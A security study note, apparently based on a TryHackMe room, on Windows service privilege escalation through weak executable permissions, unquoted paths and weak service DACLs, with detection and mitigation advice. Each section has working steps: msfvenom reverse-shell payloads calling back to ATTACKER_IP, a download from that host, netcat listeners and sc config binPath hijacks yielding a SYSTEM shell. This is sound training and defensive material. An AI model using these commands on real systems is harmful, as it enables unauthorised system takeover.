---
title: "Windows Services"
created: 2026-03-11
updated: 2026-12-25
type: technique
tags: [privesc, technique, windows]
---

A Windows service is a background program that runs without a user logon, under a configured account that is often `LocalSystem`. The Service Control Manager, or SCM ([[services.exe]]), starts services and manages their configuration. A low-privileged user who can modify the program of a service or its configuration can run code under that account.

---

## Reading a Service

```cmd
sc qc <service>
```

- **BINARY_PATH_NAME** — the executable it runs
- **SERVICE_START_NAME** — the account it runs as
- **START_TYPE** — auto, manual or disabled

In Windows PowerShell, use `sc.exe` with the extension, because `sc` is an alias for `Set-Content`.

The configuration is stored in the registry under `HKLM\SYSTEM\CurrentControlSet\Services\<service>`:

![The registry key of a service: Start, ImagePath and ObjectName tell services.exe what to run, when, and under which account.](../../Attachments/figures/service-registry-key.svg)

- **ImagePath** — the executable
- **ObjectName** — the account
- **Security** — a subkey with the service's security descriptor, which holds the DACL. Not every service has it, and a default descriptor applies when it is missing

The **DACL** in that descriptor controls access to the service itself. The EXE file has its own permissions. Starting, stopping and reconfiguring a service are separate rights, and by default only administrators can reconfigure one. View it with `sc sdshow <service>`, AccessChk, or System Informer (formerly Process Hacker).

### Three Different Weaknesses

| Weakness | What you can write to | Check with |
| --- | --- | --- |
| **Weak executable permissions** | The service's EXE file | `icacls` |
| **Unquoted path** | A folder along the service's path | `sc qc`, `icacls` |
| **Weak service permissions** | The service's configuration | `accesschk64.exe` |

### Before You Start

All three need the service to **restart**. Check whether you may do that yourself:

```cmd
sc stop <service>
sc start <service>
```

If you get access denied, look at the start type. An auto-start service also restarts with the machine, so `SeShutdownPrivilege` and a reboot may be enough. Agree on reboots with the client first.

---

## Insecure Permissions on the Service Executable

If you can modify the EXE, replace it with your own.

**1. Check the file's permissions:**

```cmd
icacls C:\path\to\service.exe
```

Look for `(M)` or `(F)` on `Everyone`, `BUILTIN\Users` or `Authenticated Users`.

**2. Build a payload.** Use the `exe-service` format. A service has to answer the SCM when it starts, and a normal EXE doesn't, so Windows treats it as failed when the start timeout runs out (event 7000 or 7011):

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=7443 -f exe-service -o swap-svc.exe
python3 -m http.server 8000
```

**3. Download it on the target (PowerShell):**

```powershell
Invoke-WebRequest http://ATTACKER_IP:8000/swap-svc.exe -OutFile C:\Windows\Temp\swap-svc.exe
```

**4. Swap the files, keeping the original:**

```cmd
move C:\path\to\service.exe C:\path\to\service.exe.bak
move C:\Windows\Temp\swap-svc.exe C:\path\to\service.exe
icacls C:\path\to\service.exe /grant Everyone:F
```

The `icacls` command ensures that the account of the service can read and execute the new file.

**5. Start a listener, then restart the service:**

```bash
nc -lvnp 7443
```

```cmd
sc stop <service>
sc start <service>
```

---

## Unquoted Service Paths

If a service path contains spaces and isn't enclosed in quotes, Windows can't distinguish the program name from its arguments. It treats the part before each space as a possible program name and tries them from left to right. For this service path:

```
C:\Apps\Print Queue Agent\bin\pqagent.exe
```

Windows tries, in order:

```
C:\Apps\Print.exe
C:\Apps\Print Queue.exe
C:\Apps\Print Queue Agent\bin\pqagent.exe
```

![Windows tries an unquoted service path from left to right: it cuts at each space and adds .exe, so a planted C:\Apps\Print.exe runs before the real program is reached](../../Attachments/figures/unquoted-service-path.svg)

If you can create `Print.exe` in `C:\Apps`, it runs instead of the real service.

**1. Find candidates.** List services whose path has a space before the `.exe` and no quotes:

```powershell
Get-CimInstance Win32_Service |
    Where-Object { $_.PathName -notmatch '^"' -and ($_.PathName -split '\.exe')[0] -match '\s' } |
    Select-Object Name, StartName, StartMode, PathName
```

**2. Check that you can write to one of the folders.** The unquoted path alone isn't a vulnerability. Standard users can't write to `C:\Program Files` by default, so it usually takes a custom install folder with loose permissions:

```cmd
icacls C:\Apps
```

Look for `(AD)` or `(WD)` (create folders, create files), `(M)` or `(F)`.

**3. Build the payload, upload it and give it the matching name:**

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=7444 -f exe-service -o agent-svc.exe
```

```cmd
move C:\Windows\Temp\agent-svc.exe C:\Apps\Print.exe
icacls C:\Apps\Print.exe /grant Everyone:F
```

**4. Start a listener on 7444 and restart the service.**

---

## Insecure Service Permissions

This weakness concerns the permissions of the service object, not of its files. The right `SERVICE_CHANGE_CONFIG` allows a user to change the configuration of a service, including its program and account. `SERVICE_ALL_ACCESS` includes this right.

![Weak service permissions: with SERVICE_CHANGE_CONFIG you rewrite the program and the account of a service, and at the next start the Service Control Manager runs your file as SYSTEM](../../Attachments/figures/weak-service-permissions.svg)

**1. Read the service's DACL with AccessChk (Sysinternals):**

```cmd
accesschk64.exe -lc <service>
```

To list every service that `Users` can modify:

```cmd
accesschk64.exe users -cw *
```

**2. Build a payload and upload it to a writable folder:**

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=7445 -f exe-service -o cfg-svc.exe
nc -lvnp 7445
```

```cmd
icacls C:\Windows\Temp\cfg-svc.exe /grant Everyone:F
```

**3. Note the current configuration, then change it.** The space after each `=` is required:

```cmd
sc qc <service>
sc config <service> binPath= "C:\Windows\Temp\cfg-svc.exe" obj= LocalSystem
```

**4. Restart the service:**

```cmd
sc stop <service>
sc start <service>
```

You now have a shell as `NT AUTHORITY\SYSTEM`. Put the original `binPath` and account back when you finish.

---

## Detection and Mitigation

- **Quote every service path**, and install software under `C:\Program Files`, where users can't write
- **Audit permissions** on service files, folders and DACLs. `SERVICE_CHANGE_CONFIG` belongs to administrators only
- **Least privilege** — run services under a virtual or managed service account instead of `LocalSystem`. See [[Managed Service Accounts]]
- **Alert** on `sc config` with `binPath=`, on changes to `ImagePath` in the registry, and on a shell starting as a child of `services.exe`
- **Don't rely on 7045 and 4697** — they record the path at installation. A later `sc config` on an existing service creates neither, so use process creation with command lines (4688) and Sysmon event 13 on `ImagePath`. See [[Windows Event IDs & Attack Patterns]]
- ATT&CK: **T1574.010** (service file permissions), **T1574.009** (unquoted path), **T1574.011** (service registry permissions), **T1543.003** (creating or changing a service)

---

## Related Notes

- [[services.exe]]
- [[Windows Automated Enumeration Tools]] — WinPEAS, PrivescCheck and PowerUp find all three
- [[Scheduled Tasks & Installer Abuse]]
- [[Abusing Windows Privileges]]

## References

- [Microsoft Learn: Service Security and Access Rights](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights)
- [Microsoft Learn: CreateProcess, unquoted paths](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessa)
- [Microsoft Learn: AccessChk](https://learn.microsoft.com/en-us/sysinternals/downloads/accesschk)
- [Microsoft Learn: service-name\Security registry entry](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2003/cc780491(v=ws.10))
- Based on: TryHackMe, [*Windows Privilege Escalation*](https://tryhackme.com/room/windowsprivesc20)
